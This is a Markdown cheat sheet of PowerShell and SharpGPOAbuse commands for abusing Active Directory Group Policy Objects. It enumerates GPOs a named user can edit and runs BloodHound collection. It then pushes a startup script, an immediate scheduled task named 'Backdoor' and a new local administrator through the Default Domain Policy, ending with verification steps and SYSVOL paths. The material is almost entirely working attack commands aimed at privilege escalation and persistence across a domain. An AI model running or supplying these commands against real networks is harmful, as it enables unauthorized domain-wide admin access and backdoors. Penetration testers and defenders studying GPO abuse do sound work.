
# 🏁 GPO Enumeration & Abuse Cheat Sheet (All-In-One)

## 🔍 Basic GPO Enumeration (PowerShell)

```powershell
# List all GPOs
Get-GPO -All

# Get GPO permissions
Get-GPO -All | ForEach-Object {
    $gpo = $_
    $acl = Get-GPPermission -Guid $gpo.Id -All
    $acl | Where-Object { $_.Trustee.Name -match "joe" -and $_.Permission -match "Edit" }
}
```

## 🔐 Find GPOs You Can Edit

```powershell
Get-GPO -All | Where-Object {
    (Get-GPPermission -Guid $_.Id -All | Where-Object {
        $_.Trustee.Name -match "charlotte" -and $_.Permission -match "Edit"
    })
} | Select DisplayName
```

## 📦 BloodHound Collection for GPO Abuse

```powershell
# Full collection including ACLs (to catch GPO abuse)
Invoke-BloodHound -CollectionMethod All,ACL -OutputDirectory C:\Users\charlotte\Desktop\bloodhound
```

## 🔧 SharpGPOAbuse Usage

### ➕ Add Startup Script (Computer)

```powershell
.\SharpGPOAbuse.exe --AddComputerScript --ScriptName "startup.bat" `
--ScriptContents "whoami > C:\temp\test.txt" `
--GPOName "Default Domain Policy"
```

### ➕ Add Immediate Scheduled Task (Computer)

```powershell
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Backdoor" `
--Author "charlotte" `
--Command "cmd.exe" `
--Arguments "/c whoami > C:\temp\task.txt" `
--GPOName "Default Domain Policy" `
--Force
```

### ➕ Add Local Admin via GPO

```powershell
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount charlotte --GPOName "Default Domain Policy"
```

## 🧠 Post-GPO Abuse Tips

```powershell
# Trigger GPO immediately
gpupdate /force

# Check if user was added
net user charlotte
net localgroup Administrators
```

## 🪞 Check Applied Scripts / Tasks

```powershell
# Check for startup scripts
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Group Policy\State\Machine\Scripts\Startup"

# Check for tasks pushed by GPO
dir "\\<domain>\SYSVOL\<domain>\Policies\{GPO_GUID}\Machine\Preferences\ScheduledTasks"
```

## 📚 Useful GPO Paths

```powershell
# SYSVOL path for GPOs
\\<domain>\SYSVOL\<domain>\Policies\<GPO_GUID>

# Scheduled Tasks XML
\\<domain>\SYSVOL\<domain>\Policies\<GPO_GUID>\Machine\Preferences\ScheduledTasks\ScheduledTasks.xml

# GptTmpl.inf (Security settings including group memberships)
\\<domain>\SYSVOL\<domain>\Policies\<GPO_GUID>\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf
```
